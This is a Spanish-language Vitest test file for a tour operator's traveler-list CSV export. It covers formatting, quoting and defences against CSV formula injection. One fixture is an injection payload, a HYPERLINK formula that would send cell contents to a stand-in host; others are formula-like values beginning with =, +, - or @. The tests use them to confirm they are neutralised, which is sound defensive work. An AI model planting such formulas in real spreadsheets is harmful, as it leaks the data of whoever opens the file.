import { describe, expect, it } from 'vitest';
import { csvFileName, travelersCsv } from '@/features/departures/model/csv';
import { departureBooking, pendingDepartureBooking, traveler } from '@tests/fixtures';

const BOM = '\uFEFF';
const HEADER =
  'Reserva;Estado;Rol;Nombre;Documento;Fecha de nacimiento;Edad a la salida;Menor de edad;Celular;Celular de emergencia;Correo;Personas de la reserva;Llegó';

const lines = (csv: string) => csv.slice(BOM.length).split('\r\n');

describe('CSV de la lista de viajeros', () => {
  it('empieza con la marca BOM de UTF-8, separa con «;» y termina cada línea con CRLF', () => {
    const csv = travelersCsv([departureBooking({ bookingId: 'b1' })], '2026-10-25');
    expect(csv.startsWith(BOM)).toBe(true);
    expect(csv.endsWith('\r\n')).toBe(true);
    expect(lines(csv)[0]).toBe(HEADER);
  });

  it('escribe una fila por viajero, cada una con su llegada: quien compra y luego cada acompañante', () => {
    const csv = travelersCsv([departureBooking({ bookingId: 'b1', attendance: [true, false] })], '2026-10-25');
    expect(lines(csv)).toEqual([
      HEADER,
      'DIV-b1;Confirmada;Comprador;Laura Vélez Restrepo;CC 1.037.654.321;1996-03-14;30;;300 482 1177;3115550101;laura.velez@gmail.com;2;Sí',
      'DIV-b1;Confirmada;Acompañante;Sebastián Vélez Ríos;CC 1.020.304.050;1994-07-02;32;;3201112233;3115550101;;2;No',
      '',
    ]);
  });

  it('marca a los menores de edad según su edad el día de la salida', () => {
    const child = traveler({ fullName: 'Mateo Vélez', documentType: 'rc', documentNumber: '1100', birthDate: '2015-02-01' });
    const csv = travelersCsv([departureBooking({ bookingId: 'b1', companions: [child] })], '2026-10-25');
    expect(lines(csv)[2]).toBe('DIV-b1;Confirmada;Acompañante;Mateo Vélez;Registro civil 1100;2015-02-01;11;Sí;300 482 1177;3115550101;laura.velez@gmail.com;2;');
  });

  it('una reserva sin pagar va con una sola fila: el nombre corto y nada más', () => {
    const csv = travelersCsv([pendingDepartureBooking({ bookingId: 'b2' })], '2026-10-25');
    expect(lines(csv)).toEqual([HEADER, 'DIV-b2;Pendiente de pago;Comprador;Valentina R.;;;;;;;;2;', '']);
  });

  it('«Llegó» es de cada persona: vacío sin registrar, «Sí» si llegó y «No» si no se presentó', () => {
    const row = (attendance: boolean | null) =>
      lines(travelersCsv([departureBooking({ bookingId: 'b1', companions: [], pax: 1, attendance: [attendance] })], '2026-10-25'))[1];
    expect(row(null).endsWith(';1;')).toBe(true);
    expect(row(true).endsWith(';1;Sí')).toBe(true);
    expect(row(false).endsWith(';1;No')).toBe(true);
  });

  it('un cupo pagado sin acompañante registrado va en su fila, «Sin datos», con su llegada: las filas suman las personas de la reserva', () => {
    const old = departureBooking({ bookingId: 'b1', pax: 3, companions: [], attendance: [true, null, true] });
    expect(lines(travelersCsv([old], '2026-10-25')).slice(2)).toEqual([
      'DIV-b1;Confirmada;Acompañante;Sin datos;;;;;;;;3;',
      'DIV-b1;Confirmada;Acompañante;Sin datos;;;;;;;;3;Sí',
      '',
    ]);
  });

  it('escapa comillas, punto y coma y saltos de línea entre comillas', () => {
    const odd = traveler({ fullName: 'Ana "Anita"; Ruiz', phone: '300\n111' });
    const csv = travelersCsv([departureBooking({ bookingId: 'b1', buyer: odd, companions: [], pax: 1 })], '2026-10-25');
    expect(csv).toContain('"Ana ""Anita""; Ruiz"');
    expect(csv).toContain('"300\n111"');
    // El salto de línea escapado no parte la fila: los registros se separan solo con CRLF.
    expect(lines(csv).filter((l) => l.startsWith('DIV-b1'))).toHaveLength(1);
  });

  it('neutraliza fórmulas: un valor que empieza por =, +, -, @ o tabulador va con un apóstrofo delante (inyección de CSV)', () => {
    // Los nombres los escribe el viajero o quien compra: Excel ejecutaría «=HYPERLINK(…)» al abrir el archivo.
    const evil = traveler({
      fullName: '=HYPERLINK("http://x.example/?d="&A1;"clic")',
      phone: '+5491155328890',
      emergencyPhone: '-3001112233',
      email: '@SUM(1+1)',
    });
    const tabbed = traveler({ fullName: '\tAna Ruiz' });
    const csv = travelersCsv(
      [
        departureBooking({ bookingId: 'b1', buyer: evil, companions: [], pax: 1 }),
        departureBooking({ bookingId: 'b2', buyer: tabbed, companions: [], pax: 1 }),
      ],
      '2026-10-25',
    );
    expect(csv).toContain(`"'=HYPERLINK(""http://x.example/?d=""&A1;""clic"")"`);
    expect(csv).toContain(";'+5491155328890;");
    expect(csv).toContain(";'-3001112233;");
    expect(csv).toContain(";'@SUM(1+1);");
    expect(csv).toContain(";'\tAna Ruiz;");
    // Lo que no empieza por esos caracteres queda igual.
    expect(csv).toContain(';CC 1.037.654.321;');
  });

  it('neutraliza lo que Excel leería como fórmula: con apóstrofo delante, también tras un retorno o con «;» dentro', () => {
    const csv = travelersCsv(
      [
        departureBooking({ bookingId: 'b1', pax: 1, companions: [], buyer: traveler({ fullName: '\r=1+1' }) }),
        departureBooking({ bookingId: 'b2', pax: 1, companions: [], buyer: traveler({ fullName: '=A1;B1' }) }),
      ],
      '2026-10-25',
    );
    expect(csv).toContain(`"'\r=1+1"`);
    expect(csv).toContain(`;"'=A1;B1";`);
  });

  it('entrecomilla también lo que lleva coma: con «,» como separador de la hoja, no se parte en una celda que empiece por fórmula', () => {
    const csv = travelersCsv(
      [departureBooking({ bookingId: 'b1', pax: 1, companions: [], buyer: traveler({ fullName: 'x,=1+1', email: 'a,@b' }) })],
      '2026-10-25',
    );
    expect(csv).toContain(';"x,=1+1";');
    expect(csv).toContain(';"a,@b";');
  });

  it('sin reservas es solo la cabecera', () => {
    expect(lines(travelersCsv([], '2026-10-25'))).toEqual([HEADER, '']);
  });
});

describe('nombre del archivo CSV', () => {
  it('lista-viajeros-<plan>-<fecha>.csv con el plan en minúsculas, sin tildes ni símbolos', () => {
    expect(csvFileName('Comuna 13 + cable tour', '2026-11-06')).toBe('lista-viajeros-comuna-13-cable-tour-2026-11-06.csv');
    expect(csvFileName('  ¡Cañón del Río! ', '2026-11-06')).toBe('lista-viajeros-canon-del-rio-2026-11-06.csv');
  });

  it('un título sin letras ni números se omite', () => {
    expect(csvFileName('???', '2026-11-06')).toBe('lista-viajeros-2026-11-06.csv');
  });
});
